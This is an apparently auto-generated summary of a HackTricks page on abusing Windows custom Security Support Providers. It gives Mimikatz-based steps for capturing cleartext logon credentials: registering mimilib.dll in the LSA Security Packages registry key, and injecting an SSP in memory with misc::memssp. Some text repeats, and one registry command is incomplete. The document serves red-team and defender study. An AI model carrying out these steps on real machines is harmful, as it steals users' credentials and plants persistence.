# Custom SSP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-19EC38416C88639C`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/custom-ssp.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/custom-ssp.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn what is a SSP (Security Support Provider) here.\ You can create you own SSP to capture in clear text the credentials used to access the machine.

## Concept

Learn what is a SSP (Security Support Provider) here.\ You can create you own SSP to capture in clear text the credentials used to access the machine.

## Objective

Reproduce the documented solution for Custom SSP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Mimilib
- Mimilib (command 2)
- In memory

## Tools

file

## Phases

### analysis: Mimilib

You can use the mimilib.dll binary provided by Mimikatz. This will log inside a file all the credentials in clear text.\ Drop the dll in C:\Windows\System32\\ Get a list existing LSA Security Packages: {% code title="attacker@target" %} Add mimilib.dll to the Security Support Provider list (Security Packages): And after a reboot all credentials can be found in clear text in C:\Windows\System32\kiwissp.log

```bash
PS C:\> reg query hklm\system\currentcontrolset\control\lsa\ /v "Security Packages"

HKEY_LOCAL_MACHINE\system\currentcontrolset\control\lsa
    Security Packages    REG_MULTI_SZ    kerberos\0msv1_0\0schannel\0wdigest\0tspkg\0pku2u
```

### analysis: Mimilib (command 2)

You can use the mimilib.dll binary provided by Mimikatz. This will log inside a file all the credentials in clear text.\ Drop the dll in C:\Windows\System32\\ Get a list existing LSA Security Packages: {% code title="attacker@target" %} Add mimilib.dll to the Security Support Provider list (Security Packages): And after a reboot all credentials can be found in clear text in C:\Windows\System32\kiwissp.log

```bash
reg add "hklm\system\currentcontrolset\control\lsa\" /v "Security Packages"
```

### analysis: In memory

You can also inject this in memory directly using Mimikatz (notice that it could be a little bit unstable/not working): This won't survive reboots.

```bash
privilege::debug
misc::memssp
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/custom-ssp.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/custom-ssp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
